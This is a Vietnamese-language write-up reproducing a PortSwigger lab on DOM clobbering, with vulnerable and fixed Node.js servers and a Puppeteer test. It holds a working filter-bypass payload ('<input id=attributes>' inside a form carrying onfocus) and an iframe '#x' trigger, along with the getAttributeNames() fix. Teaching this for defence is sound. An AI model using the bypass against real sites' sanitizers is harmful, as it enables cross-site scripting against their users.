# Lab: Clobbering DOM attributes để bypass HTML filters (Bản tiếng Việt)

> **PortSwigger Web Security Academy — EXPERT** · tái hiện white-box (Node.js/Express + Docker)
>
> **URL lab gốc:** https://portswigger.net/web-security/dom-based-vulnerabilities/dom-clobbering/lab-dom-clobbering-attributes-to-bypass-html-filters
> **Mục tiêu:** bypass một HTML filter (HTMLJanitor) bằng DOM clobbering để inject một `onfocus` handler gọi `print()`.

Tái hiện white-box: thay vì click mù, bạn đọc đúng source làm lab này có thể giải được, lần theo luồng dữ liệu, móc nối DOM clobbering với client-side sanitizer bypass, rồi tái hiện chính xác giải pháp chính thức trên container của bạn.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up --build
```

| Service | URL | Chạy gì |
|---|---|---|
| `lab` | http://localhost:5100 | **Server lỗi** (`server.js` + `janitor.js`) — tấn công vào đây |
| `lab-secure` | http://localhost:5101 | **Server đã fix** (`secure-server.js` + `janitor-secure.js`) — so sánh để thấy điểm khác biệt |

Không có Docker? `npm install && PORT=5100 node server.js` (lỗi) hoặc `PORT=5101 node secure-server.js` (đã fix).

---

## 2. Thử thách

Ứng dụng là một **blog** với các bài viết và hệ thống bình luận. Bình luận cho phép HTML, nhưng được **sanitize phía client** bởi thư viện **HTMLJanitor** (`janitor.js`), loại bỏ các thuộc tính nguy hiểm như `onfocus`, `onclick`, `onerror`, v.v.

Sanitizer duyệt qua thuộc tính `attributes` của mỗi element trong một vòng lặp for:

```js
var attrs = el.attributes;
for (var a = 0; a < attrs.length; a++) {
    // strip các thuộc tính nguy hiểm...
}
```

**Lỗ hổng:** `element.attributes` là một **named property** trên DOM element. Nếu attacker inject một element con với `id="attributes"` (hoặc `name="attributes"`), cơ chế **DOM clobbering** của trình duyệt sẽ shadow `NamedNodeMap` gốc bằng element do attacker kiểm soát. Object bị clobber không có thuộc tính `length` dạng số, nên vòng lặp for không bao giờ chạy — **tất cả các thuộc tính đều sống sót không bị sanitize**.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — đăng bình luận clobbering

Vào một bài blog (ví dụ post 3) và gửi bình luận này:

```html
<form id=x tabindex=0 onfocus=print()><input id=attributes>
```

### Bước 2 — hiểu tại sao nó bypass được filter

Khi trình duyệt parse HTML của bình luận:

```html
<form id="x" tabindex="0" onfocus="print()">
  <input id="attributes">
</form>
```

`<input id="attributes">` trở thành một **named property** trên `<form>`: `form.attributes`. Điều này **shadow** `NamedNodeMap` gốc mà thông thường sẽ liệt kê các thuộc tính của form (`id`, `tabindex`, `onfocus`).

Vòng lặp của sanitizer:

```js
var attrs = form.attributes;  // Trả về <input>, KHÔNG phải NamedNodeMap!
for (var a = 0; a < attrs.length; a++) {  // attrs.length === undefined -> loop không chạy
    // strip các thuộc tính nguy hiểm...
}
```

Vì `attrs.length` là `undefined`, điều kiện `a < undefined` luôn `false`, và thân vòng lặp không bao giờ thực thi. **Thuộc tính `onfocus=print()` sống sót.**

### Bước 3 — trigger exploit qua iframe + URL fragment

Exploit server embed bài blog trong một iframe và append `#x` vào URL sau một khoảng delay:

```html
<iframe src="http://localhost:5100/post?postId=3"
        onload="setTimeout(()=>this.src=this.src+'#x',500)"></iframe>
```

1. Iframe load bài blog với bình luận độc hại.
2. Sau 500ms, `#x` được append vào URL của iframe.
3. Trình duyệt scroll đến và **focus** element có `id="x"` (cái `<form>`).
4. Sự kiện `onfocus` fire → `print()` được gọi.

Delay 500ms đảm bảo bình luận đã được render trước khi fragment navigation trigger sự kiện focus.

> **Lưu ý:** Lab này chỉ hoạt động trên Chrome/Chromium. Firefox xử lý DOM clobbering của `attributes` khác đi.

---

## 4. White-box: code lỗ hổng

### `janitor.js` (sanitizer lỗi)

```js
function sanitizeElement(element) {
    // ... xóa các tag bị chặn ...

    var allElements = element.querySelectorAll('*');
    var elements = [element];
    for (var i = 0; i < allElements.length; i++) {
        elements.push(allElements[i]);
    }

    for (var e = 0; e < elements.length; e++) {
        var el = elements[e];

        // --- CODE LỖI ---
        var attrs = el.attributes;  // CÓ THỂ BỊ CLOBBER!
        for (var a = 0; a < attrs.length; a++) {
            var attrName = attrs[a].name.toLowerCase();
            if (BLOCKED_ATTRS.indexOf(attrName) !== -1) {
                el.removeAttribute(attrs[a].name);
            }
        }
        // --- HẾT CODE LỖI ---
    }
}
```

**Luồng dữ liệu của cuộc tấn công:**

```
bình luận của attacker
   │  <form id=x tabindex=0 onfocus=print()><input id=attributes>
   ▼
server lưu raw HTML
   └─ POST /comment → comments[postId].push(rawHtml)
   ▼
trang bài blog
   └─ var rawComments = ["<form id=x ...><input id=attributes>"]
   └─ HTMLJanitor.sanitize(rawHtml) → sanitize phía client
        │
        ▼
   trình duyệt parse HTML
        └─ <form id=x> có named child: form.attributes → <input> element
        └─ sanitizer đọc form.attributes → nhận <input>, không phải NamedNodeMap
        └─ form.attributes.length === undefined → vòng lặp filter bị bỏ qua
        └─ onfocus=print() SỐNG SÓT
   ▼
exploit server
   └─ <iframe src="...post?postId=3" onload="...src+='#x'">
   └─ fragment #x → trình duyệt focus <form id=x>
   └─ onfocus fire → print() được gọi  ← ĐẠT XSS
```

---

## 5. Tìm hiểu sâu về DOM clobbering

**DOM clobbering** là một kỹ thuật trong đó HTML do attacker inject tạo ra các named property trên DOM element để shadow các thuộc tính hoặc method có sẵn.

Các target clobbering phổ biến:

| Target | Element clobbering | Hiệu ứng |
|---|---|---|
| `element.attributes` | `<input id="attributes">` bên trong element | Vòng lặp filter của sanitizer bị break |
| `element.id` | `<input name="id">` | Ghi đè id của element |
| `form.submit` | `<input name="submit">` | Shadow method `form.submit()` |
| `document.forms` | `<img name="forms">` | Có thể shadow collection `document.forms` |
| `window.variable` | `<img name="variable">` | Tạo biến global qua named access |

Trong lab này, điểm chính là `form.attributes` là một **named property access** trên form element. Khi một element con có `id="attributes"`, thuật toán named-property visibility của đặc tả HTML khiến `form.attributes` trả về element `<input>` con thay vì `NamedNodeMap` gốc.

Sanitizer giả định `el.attributes` luôn trả về một `NamedNodeMap` có thuộc tính `length` dạng số. DOM clobbering phá vỡ giả định này.

---

## 6. Xác minh bằng Puppeteer

Script `tests/verify.js` dùng Puppeteer (headless Chromium) để tự động hoá toàn bộ quá trình xác minh:

```bash
cd tests
npm install
node verify.js
```

Kết quả mong đợi:

```
=== Lab: Clobbering DOM attributes to bypass HTML filters (EXPERT) ===
Using Puppeteer (headless Chrome) for browser-accurate testing

=== Testing VULNERABLE server (port 5100) ===
[OK]   Exploit comment posted successfully
[OK]   Clobbered <form id=x> exists in DOM
[OK]   onfocus attribute SURVIVED sanitization (DOM clobbering works)
[OK]   tabindex attribute survived
[OK]   <input id=attributes> is inside the form (clobbering element)
[OK]   form.attributes is CLOBBERED by <input id=attributes>
[OK]   print() was called via exploit chain (iframe + #x auto-focus)

=== Testing SECURE server (port 5101) ===
[OK]   onfocus attribute was STRIPPED by secure sanitizer
[OK]   print() was NOT called on secure server

=== Testing NORMAL page (no exploit) ===
[OK]   Blog home page loads
[OK]   Benign HTML comment renders correctly

========================================
RESULT: SOLVED (11 passed, 0 failed)
========================================
```

---

## 7. Các bản fix ([`janitor-secure.js`](janitor-secure.js))

Phiên bản secure (port **5101**) fix sanitizer bằng cách dùng `getAttributeNames()` thay vì thuộc tính `attributes` có thể bị clobber:

```js
// LỖI:
var attrs = el.attributes;          // có thể bị clobber bởi <input id=attributes>
for (var a = 0; a < attrs.length; a++) {
    var attrName = attrs[a].name.toLowerCase();
    // ...
}

// AN TOÀN:
var attrNames = el.getAttributeNames();  // method trên prototype, miễn nhiễm với clobbering
for (var a = 0; a < attrNames.length; a++) {
    var attrName = attrNames[a].toLowerCase();
    if (BLOCKED_ATTRS.indexOf(attrName) !== -1) {
        el.removeAttribute(attrNames[a]);
    }
}
```

**Tại sao cách này hoạt động:** `getAttributeNames()` là một method trên `Element.prototype`. Nó không thể bị shadow bởi các named DOM property (chỉ ảnh hưởng đến truy cập named property ở mức instance). Ngay cả khi attacker inject `<input id="getAttributeNames">`, việc gọi `el.getAttributeNames()` vẫn thực thi prototype method, không phải property bị clobber.

| Input tấn công | Vulnerable (5100) | Fixed (5101) |
|---|---|---|
| `<form id=x onfocus=print()><input id=attributes>` | **onfocus sống sót, print() chạy** | onfocus bị strip bởi `getAttributeNames()` |
| `<b>hello</b>` | render đậm | render đậm |
| `<script>alert(1)</script>` | xóa thẻ script | xóa thẻ script |

---

## 8. Checklist học tập

- [ ] Giải thích DOM clobbering là gì và named properties shadow các thuộc tính DOM có sẵn như thế nào.
- [ ] Giải thích tại sao `form.attributes` trả về element `<input id="attributes">` thay vì `NamedNodeMap`.
- [ ] Giải thích tại sao vòng lặp for của sanitizer không bao giờ chạy khi `attributes` bị clobber.
- [ ] Giải thích toàn bộ chuỗi exploit: inject comment → DOM clobbering → bypass sanitizer → iframe + `#x` → `onfocus` → `print()`.
- [ ] Giải thích tại sao `getAttributeNames()` miễn nhiễm với DOM clobbering.
- [ ] Tái hiện solution chính thức trên `localhost:5100`.
- [ ] Liệt kê các target DOM clobbering phổ biến khác (`form.submit`, `document.forms`, v.v.).

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Clobbering DOM attributes to bypass HTML filters](https://portswigger.net/web-security/dom-based-vulnerabilities/dom-clobbering/lab-dom-clobbering-attributes-to-bypass-html-filters).*
